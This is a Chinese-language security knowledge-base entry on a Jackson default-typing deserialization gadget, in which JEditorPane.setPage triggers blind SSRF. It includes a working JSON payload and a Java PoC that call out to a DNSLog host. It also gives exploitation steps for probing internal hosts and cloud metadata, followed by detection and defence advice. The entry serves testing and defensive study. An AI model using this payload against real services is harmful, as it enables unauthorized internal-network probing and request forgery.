---
id: web-java-deser-jackson-jeditorpane-setpage-ssrf
title: Jackson enableDefaultTyping 反序列化 javax.swing.JEditorPane 触发 setPage 发起 SSRF
type: scenario
domain: web
path: web/java/deserialization/jackson
technique: jackson-default-typing-jeditorpane-setpage-ssrf
tags:
- java
- deserialization
- jackson
- jackson-databind
- default-typing
- ssrf
- gadget
- jeditorpane
- javax.swing
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-22'
affected_versions: jackson-databind before 2.9.10.3; before 2.10.2（原文影响范围）
verification:
  verified_by: verifier-V1000
  verified_at: '2026-11-22T00:06:13+08:00'
  notes: '已对照原文与图片核对：影响范围 before 2.9.10.3 / before 2.10.2、enableDefaultTyping、payload、setPage→getStream→openConnection→getResponseCode→getInputStream→connect→InetAddress.getByName 全链路及 DNSLog 回连截图一致；补丁为 SubTypeValidator 黑名单加入 javax.swing.JEditorPane（issue #2642，2.9.10.4 发布说明）。未复跑 PoC。'
url: /docs/web/java/deserialization/jackson/web-java-deser-jackson-jeditorpane-setpage-ssrf/
draft: false
kb_aliases:
- Jackson JEditorPane SSRF
- javax.swing.JEditorPane gadget
- Jackson default typing SSRF
- JEditorPane setPage SSRF
---

## 一句话结论

当应用开启 Jackson `enableDefaultTyping()` 并对不可信输入做 `readValue(..., Object.class)` 时，反序列化 `["javax.swing.JEditorPane",{"page":"http://attacker"}]` 会让 Jackson 调用 `JEditorPane.setPage(URL)`；`setPage` 内部经 `getStream()` → `URL.openConnection()` → `HttpURLConnection.getInputStream()/connect()` 一路走到 `InetAddress.getByName()`，由目标服务器向攻击者可控地址发起 HTTP 请求，构成 SSRF（盲打、可做 DNSLog 出网探测与内网端口/服务探测）。

## 原理

- Jackson 多态反序列化：开启 default typing 后，输入中的类型标识会让 Jackson 实例化任意可访问类并调用其 setter；`javax.swing.JEditorPane` 来自 JDK，无需额外依赖，`page` 属性对应 `setPage(URL)`。
- `JEditorPane.setPage(URL page)`：`getPage()` 为 null，`loaded == null` 使条件成立，随后 `int p = getAsynchronousLoadPriority(getDocument())`；`PlainDocument` 的 `getAsynchronousLoadPriority` 返回 -1（不支持异步），进入 `p < 0` 分支执行 `InputStream in = getStream(page)`。
- `JEditorPane.getStream(URL page)`：`page.openConnection()` 得到 `HttpURLConnection`（JDK 内建 handler），`getResponseCode()` → `getInputStream()`。
- `HttpURLConnection.getInputStream()`：设置 `connecting=true`，`getInputStream0()` 中 `doInput` 为 true、`rememberedException` 为 null、`streaming()` 为 false，最终 `connect()` → `plainConnect()` → `plainConnect0()` → `getNewHttpClient()` → `HttpClient.New()` → `openServer()` → `NetworkClient.doConnect()`。
- `NetworkClient.doConnect()` 执行 `socket.connect(new InetSocketAddress(host, port))`，`InetSocketAddress` 构造器调用 `InetAddress.getByName(host)` 做 DNS 解析——这是 SSRF 出网的根因点；后续 Socket 连接目标端口。
- 因仅能触发请求、拿不回响应体，利用价值为盲 SSRF：DNSLog 验证出网、内网主机/端口存活探测、访问内网无鉴权 GET 接口（有副作用时）。
- 补丁方式是把 `javax.swing.JEditorPane` 加入 `SubTypeValidator` 黑名单（issue #2642，2.9.10.4/2.10.3 系列发布说明），属黑名单治标手段。

## 触发条件

- 服务端使用 jackson-databind（原文影响范围 before 2.9.10.3 / before 2.10.2）且开启了 `enableDefaultTyping()`（或等价的可控多态类型），反序列化目标为 `Object.class` 等宽容类型。
- 攻击者可控制 JSON 输入。
- 目标可访问攻击者地址（出网/DNS 可达），或需探测的内网目标。
- 仅用于授权测试/CTF。

## 利用步骤

1. 确认目标接口把用户 JSON 交给开启 default typing 的 ObjectMapper（例如 `mapper.readValue(input, Object.class)`）。
2. 构造 payload：`["javax.swing.JEditorPane",{"page":"http://<dnslog或内网地址>"}]`。
3. 发送后观察 DNSLog/HTTP 回连，或据响应时间差判断内网端口开放情况。
4. 若要指向内网服务，替换 page 为 `http://内网IP:端口/路径`；注意 JEditorPane 用 GET、对 3xx 会再请求重定向（`setInstanceFollowRedirects(false)` 仅影响该连接的自动跟随逻辑，代码里显式处理 redirect 时会再次打开新 URL）。

## PoC

原文最小 PoC：

```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
String payload = "[\"javax.swing.JEditorPane\",{\"page\":\"http://qb7fky.dnslog.cn\"}]";
mapper.readValue(payload, Object.class);
```

DNSLog 端收到解析/HTTP 请求即证明 SSRF 成立。

## 变体与关联

- 同类 Jackson default typing gadget 多为「setter/构造器直接产生网络或 JNDI 访问」：如 JdbcRowSetImpl 的 JNDI lookup、各类 DataSource 的 JDBC URL。
- 与 SSRF 通用手法关联：目标若在云上，可尝试指向元数据地址（169.254.169.254 等），但本 gadget 只能发 GET 且不回显响应，需结合盲打/副作用利用。
- 黑名单可被后续新 gadget 绕过，历史上 Jackson 黑名单持续追加。

## 检测与防御

- 检测：反序列化输入中出现 `javax.swing.JEditorPane`、`JEditorPane` 类型名；JVM 侧监控 `JEditorPane.setPage`/`URL.openConnection` 的非预期调用；出网侧监控应用对未知域名的 DNS 与 HTTP 请求。
- 防御：不要对不可信数据开启 default typing/多态类型；使用白名单 `PolymorphicTypeValidator`；升级 jackson-databind 至修复版本（黑名单加入 JEditorPane）；出网限制（egress 白名单）。
